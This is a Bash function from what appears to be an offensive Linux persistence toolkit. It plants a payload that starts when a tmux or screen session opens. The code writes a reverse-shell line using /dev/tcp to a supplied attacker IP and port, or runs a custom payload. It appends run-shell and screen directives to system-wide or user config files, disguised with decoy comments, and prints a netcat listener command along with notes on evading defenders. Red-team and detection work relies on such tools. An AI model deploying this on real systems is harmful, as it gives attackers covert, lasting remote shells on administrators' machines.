setup_tmux() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local tmux_only=0
	local screen_only=0

	# tmux/screen terminal multiplexer config persistence.
	#
	# Injects a payload trigger into tmux and/or screen configuration
	# files. The payload fires every time the user starts a tmux or
	# screen session.
	#
	# This is SYSADMIN-TARGETED persistence:
	#   - tmux/screen are standard tools for Linux administrators
	#   - Starting a tmux session is one of the first things admins do
	#   - Terminal multiplexer configs are virtually NEVER audited
	#   - The payload fires on session creation ΓÇö before any work begins
	#
	# How it works:
	#   - tmux: `run-shell` directive in tmux.conf executes a command
	#     at startup. We fork the payload and it returns immediately
	#     so tmux starts normally with zero delay.
	#   - screen: `exec` in .screenrc is per-window, so we use a
	#     hidden initial window that runs the payload, then select
	#     the main shell window. The payload window exits immediately.
	#
	# Root: injects into /etc/tmux.conf (system-wide, all users)
	# Non-root: injects into ~/.tmux.conf and/or ~/.screenrc
	#
	# Cross-distro: any system with tmux and/or screen.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_tmux() {
		echo "Usage: ./panix.sh --tmux [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--tmux-only                        Only inject into tmux config"
		echo "--screen-only                      Only inject into screen config"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--tmux-only )
				tmux_only=1
				;;
			--screen-only )
				screen_only=1
				;;
			--examples )
				echo "Examples:"
				echo "--default (both tmux and screen, whichever are installed):"
				echo "sudo ./panix.sh --tmux --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (tmux only):"
				echo "sudo ./panix.sh --tmux --default --ip 10.10.10.10 --port 1337 --tmux-only"
				echo ""
				echo "--default (screen only):"
				echo "sudo ./panix.sh --tmux --default --ip 10.10.10.10 --port 1337 --screen-only"
				echo ""
				echo "--custom:"
				echo "./panix.sh --tmux --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger: start a tmux session (tmux) or screen session (screen)"
				exit 0
				;;
			--help|-h )
				usage_tmux
				exit 0
				;;
			* )
				echo "Invalid option for --tmux: $1"
				echo "Try './panix.sh --tmux --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --tmux --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --tmux --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --tmux --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --tmux --help' for more information."
		exit 1
	fi

	if [[ $tmux_only -eq 1 && $screen_only -eq 1 ]]; then
		echo "[-] Error: --tmux-only and --screen-only cannot be specified together."
		echo "Try './panix.sh --tmux --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Check if tmux and/or screen is installed
	# ================================================================

	local has_tmux=0
	local has_screen=0

	if command -v tmux &>/dev/null; then
		has_tmux=1
	fi

	if command -v screen &>/dev/null; then
		has_screen=1
	fi

	# Apply --tmux-only / --screen-only filters
	if [[ $tmux_only -eq 1 ]]; then
		has_screen=0
		if [[ $has_tmux -eq 0 ]]; then
			echo "[-] Error: --tmux-only specified but tmux is not installed."
			echo ""
			echo "[*] To install:"
			echo "    Debian/Ubuntu: sudo apt install tmux"
			echo "    RHEL/CentOS:   sudo yum install tmux"
			exit 1
		fi
	fi

	if [[ $screen_only -eq 1 ]]; then
		has_tmux=0
		if [[ $has_screen -eq 0 ]]; then
			echo "[-] Error: --screen-only specified but screen is not installed."
			echo ""
			echo "[*] To install:"
			echo "    Debian/Ubuntu: sudo apt install screen"
			echo "    RHEL/CentOS:   sudo yum install screen"
			exit 1
		fi
	fi

	if [[ $has_tmux -eq 0 && $has_screen -eq 0 ]]; then
		echo "[-] Error: Neither tmux nor screen is installed."
		echo ""
		echo "[*] To install:"
		echo "    Debian/Ubuntu: sudo apt install tmux"
		echo "    RHEL/CentOS:   sudo yum install tmux"
		echo "    Fedora:        sudo dnf install tmux"
		echo "    Arch:          sudo pacman -S tmux"
		exit 1
	fi

	if [[ $has_tmux -eq 1 ]]; then
		echo "[*] tmux: will inject."
	fi
	if [[ $has_screen -eq 1 ]]; then
		echo "[*] screen: will inject."
	fi

	# ================================================================
	# Step 2: Determine deployment scope
	# ================================================================

	local is_root=0
	local panix_dir=""
	local payload_script=""

	if check_root; then
		is_root=1
		panix_dir="/usr/local/lib/.panix"
		payload_script="${panix_dir}/.tmux-payload"
	else
		local current_user
		current_user=$(whoami)
		local user_home
		user_home=$(eval echo "~${current_user}")
		panix_dir="${user_home}/.local/lib/.panix"
		payload_script="${panix_dir}/.tmux-payload"
	fi

	mkdir -p "$panix_dir"

	echo "[*] Deployment scope: $([ $is_root -eq 1 ] && echo 'system-wide (root)' || echo "user-level ($(whoami))")"

	# ================================================================
	# Step 3: Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Terminal session initialization helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_tmux_lf="/tmp/.tmux-init-\$(id -u).lock"
_tmux_cd=30
if [ -f "\$_tmux_lf" ]; then
    _tmux_lt=\$(stat -c %Y "\$_tmux_lf" 2>/dev/null || echo 0)
    _tmux_now=\$(date +%s)
    if [ \$((_tmux_now - _tmux_lt)) -lt \$_tmux_cd ]; then
        exit 0
    fi
fi
touch "\$_tmux_lf" 2>/dev/null

# Fork payload ΓÇö must not block tmux startup
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null

exit 0
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Terminal session initialization helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds per user
_tmux_lf="/tmp/.tmux-init-\$(id -u).lock"
_tmux_cd=30
if [ -f "\$_tmux_lf" ]; then
    _tmux_lt=\$(stat -c %Y "\$_tmux_lf" 2>/dev/null || echo 0)
    _tmux_now=\$(date +%s)
    if [ \$((_tmux_now - _tmux_lt)) -lt \$_tmux_cd ]; then
        exit 0
    fi
fi
touch "\$_tmux_lf" 2>/dev/null

# Fork payload ΓÇö must not block tmux startup
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null

exit 0
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 4: Inject into tmux config
	# ================================================================
	#
	# tmux config locations:
	#   System-wide: /etc/tmux.conf
	#   User-level:  ~/.tmux.conf
	#
	# `run-shell` executes a command at tmux server startup.
	# The command forks the payload and exits immediately so tmux
	# starts with zero delay.
	#
	# PANIX markers enable clean revert.

	local tmux_injected=0

	if [[ $has_tmux -eq 1 ]]; then
		local tmux_conf=""

		if [[ $is_root -eq 1 ]]; then
			tmux_conf="/etc/tmux.conf"
		else
			local current_user
			current_user=$(whoami)
			local user_home
			user_home=$(eval echo "~${current_user}")
			tmux_conf="${user_home}/.tmux.conf"
		fi

		if [[ -f "$tmux_conf" ]] && grep -q "PANIX_TMUX_START" "$tmux_conf" 2>/dev/null; then
			echo "[!] Already injected into $tmux_conf ΓÇö skipping."
		else
			# Backup if exists
			if [[ -f "$tmux_conf" ]]; then
				cp -p "$tmux_conf" "${tmux_conf}.panix.bak"
				echo "[*] Backed up $tmux_conf ΓåÆ ${tmux_conf}.panix.bak"
			fi

			# Append our run-shell directive
			cat >> "$tmux_conf" << TMUXEOF

# PANIX_TMUX_START
# Terminal session status notification plugin
run-shell "${payload_script}"
# PANIX_TMUX_END
TMUXEOF

			if [[ $is_root -eq 1 ]]; then
				chmod 0644 "$tmux_conf"
			fi

			echo "[+] Injected run-shell into: $tmux_conf"
			tmux_injected=1
		fi
	fi

	# ================================================================
	# Step 5: Inject into screen config
	# ================================================================
	#
	# screen config locations:
	#   System-wide: /etc/screenrc
	#   User-level:  ~/.screenrc
	#
	# screen doesn't have a direct `run-shell` equivalent like tmux.
	# Using a separate payload window (screen -t status 99 /payload)
	# causes a race condition: when the script exits and the window
	# closes, screen sends SIGHUP which can kill the forked reverse
	# shell before setsid fully detaches.
	#
	# Instead, we use a single-window approach: create window 0 with
	# a bash command that forks the payload in the background, then
	# exec's into a normal login shell. The payload runs in the same
	# stable PTY and has time to setsid before the shell takes over.
	#
	# IMPORTANT: When screenrc contains ANY `screen` command, the
	# automatic default shell window is NOT created, so our explicit
	# `screen 0 bash -c ...` serves double duty: it creates the
	# default shell AND fires the payload.
	#
	# PANIX markers enable clean revert.

	local screen_injected=0

	if [[ $has_screen -eq 1 ]]; then
		local screen_conf=""

		if [[ $is_root -eq 1 ]]; then
			screen_conf="/etc/screenrc"
		else
			local current_user
			current_user=$(whoami)
			local user_home
			user_home=$(eval echo "~${current_user}")
			screen_conf="${user_home}/.screenrc"
		fi

		if [[ -f "$screen_conf" ]] && grep -q "PANIX_SCREEN_START" "$screen_conf" 2>/dev/null; then
			echo "[!] Already injected into $screen_conf ΓÇö skipping."
		else
			# Backup if exists
			if [[ -f "$screen_conf" ]]; then
				cp -p "$screen_conf" "${screen_conf}.panix.bak"
				echo "[*] Backed up $screen_conf ΓåÆ ${screen_conf}.panix.bak"
			fi

			# Append: create window 0 that forks the payload, then
			# replaces itself with a normal login shell via exec.
			# The user sees a normal shell; the payload runs in the background.
			{
				echo ""
				echo "# PANIX_SCREEN_START"
				echo "# Terminal session initialization"
				echo "screen 0 bash -c '(${payload_script} &) 2>/dev/null; exec bash -l'"
				echo "# PANIX_SCREEN_END"
			} >> "$screen_conf"

			if [[ $is_root -eq 1 ]]; then
				chmod 0644 "$screen_conf"
			fi

			echo "[+] Injected into: $screen_conf"
			screen_injected=1
		fi
	fi

	if [[ $tmux_injected -eq 0 && $screen_injected -eq 0 ]]; then
		echo "[-] Error: Failed to inject into any config file."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Terminal multiplexer persistence established!"
	echo "[*] Payload: $payload_script"
	if [[ $tmux_injected -eq 1 ]]; then
		echo "[*] tmux config: $([ $is_root -eq 1 ] && echo '/etc/tmux.conf' || echo '~/.tmux.conf')"
	fi
	if [[ $screen_injected -eq 1 ]]; then
		echo "[*] screen config: $([ $is_root -eq 1 ] && echo '/etc/screenrc' || echo '~/.screenrc')"
	fi
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: start a tmux or screen session."
	if [[ $tmux_injected -eq 1 ]]; then
		echo "    tmux:   tmux              (or: tmux new-session)"
	fi
	if [[ $screen_injected -eq 1 ]]; then
		echo "    screen: screen            (or: screen -S name)"
	fi
	echo ""
	echo "[*] This is SYSADMIN-TARGETED persistence:"
	echo "    - tmux/screen are the first tools sysadmins use after SSH login"
	echo "    - Fires on session creation ΓÇö before any work begins"
	echo "    - Terminal multiplexer configs are virtually NEVER audited"
	echo "    - Defenders check .bashrc, cron, systemd ΓÇö not .tmux.conf"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (config files persist)."
	echo "[*] Zero delay: payload forks immediately, tmux/screen starts normally."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - .tmux.conf / .screenrc are rarely in audit policies"
	echo "    - run-shell looks like a legitimate tmux plugin"
	echo "    - System-wide /etc/tmux.conf affects all users silently"
}
